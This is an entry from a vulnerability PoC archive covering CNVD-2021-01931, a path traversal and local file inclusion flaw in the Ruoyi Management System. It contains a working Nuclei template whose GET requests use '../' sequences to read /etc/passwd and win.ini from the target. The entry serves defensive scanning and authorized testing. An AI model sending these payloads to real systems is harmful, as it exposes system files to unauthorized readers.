---
title: 'CNVD-2021-01931: Ruoyi Management System - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ruoyi
product: Ruoyi Management System
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2021/CNVD-2021-01931.yaml
biupoc_url: https://poc.biu.life/ti/4eo49u7IgyZ7biW_oxfwYOTtkHs0TsGuepXIjrEyPd4ljKuYHt5nBKk7FhW7AT737uGP4ll3zTz2iqdhu7AqlAyJc8zY8QRKPx0jtbh5gY5cUL-TInuG
references:
- https://s4e.io/tools/ruoyi-management-system-local-file-inclusion-cnvd-2021-01931
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/%E8%8B%A5%E4%BE%9D%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E8%8B%A5%E4%BE%9D%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20%E5%90%8E%E5%8F%B0%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%20CNVD-2021-01931.md
- https://bbs.huaweicloud.com/blogs/406151
- https://github.com/wgpsec/peiqi-wiki/blob/master/PeiQi_Wiki/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/%E8%8B%A5%E4%BE%9D%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/README.md
- https://blog.51cto.com/u_16170213/6767703
- https://www.cnblogs.com/backlion/p/18896463
- https://github.com/daffainfo/my-nuclei-templates/blob/main/CNVD-2021-01931.yaml
- https://www.cnblogs.com/hmesed/p/16248923.html
- https://avd.aliyun.com/search?q=cnvd&page=234
---

# CNVD-2021-01931: Ruoyi Management System - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/4eo49u7IgyZ7biW_oxfwYOTtkHs0TsGuepXIjrEyPd4ljKuYHt5nBKk7FhW7AT737uGP4ll3zTz2iqdhu7AqlAyJc8zY8QRKPx0jtbh5gY5cUL-TInuG) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Ruoyi Management System
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The Ruoyi Management System contains a local file inclusion vulnerability that allows attackers to retrieve arbitrary files from the operating system.

## PoC

```yaml
id: CNVD-2021-01931

info:
  name: Ruoyi Management System - Local File Inclusion
  author: daffainfo,ritikchaddha
  severity: high
  description: The Ruoyi Management System contains a local file inclusion vulnerability that allows attackers to retrieve arbitrary files from the operating system.
  reference:
    - https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/%E8%8B%A5%E4%BE%9D%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E8%8B%A5%E4%BE%9D%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20%E5%90%8E%E5%8F%B0%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%20CNVD-2021-01931.md?hash=zE0KEPGJ
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N
    cvss-score: 8.6
    cwe-id: CWE-22
  metadata:
    max-request: 2
  tags: cnvd,cnvd2021,ruoyi,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/common/download/resource?resource=/profile/../../../../etc/passwd"
      - "{{BaseURL}}/common/download/resource?resource=/profile/../../../../Windows/win.ini"

    matchers-condition: or
    matchers:
      - type: regex
        part: body
        regex:
          - "root:.*:0:0"

      - type: word
        part: body
        words:
          - "bit app support"
          - "fonts"
          - "extensions"
        condition: and
# digest: 4b0a00483046022100cd5cecd76cb20bcce4a965b3e4b9a3606c8d0f7f7d14ecc8e61ba2c19a74d631022100e18d3b8ca628844b1dd35c60ed3b74bb2b330a5bf7d0e58a1d17e269398c4061:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cnvd-2021-01931-ruoyi-management-system-local-file-inclusion.yaml`](../../pocs/2025/2025_cnvd-2021-01931-ruoyi-management-system-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2021/CNVD-2021-01931.yaml
- https://s4e.io/tools/ruoyi-management-system-local-file-inclusion-cnvd-2021-01931
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/%E8%8B%A5%E4%BE%9D%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E8%8B%A5%E4%BE%9D%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20%E5%90%8E%E5%8F%B0%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%20CNVD-2021-01931.md
- https://bbs.huaweicloud.com/blogs/406151
- https://github.com/wgpsec/peiqi-wiki/blob/master/PeiQi_Wiki/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/%E8%8B%A5%E4%BE%9D%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/README.md
- https://blog.51cto.com/u_16170213/6767703
- https://www.cnblogs.com/backlion/p/18896463
- https://github.com/daffainfo/my-nuclei-templates/blob/main/CNVD-2021-01931.yaml
- https://www.cnblogs.com/hmesed/p/16248923.html
- https://avd.aliyun.com/search?q=cnvd&page=234
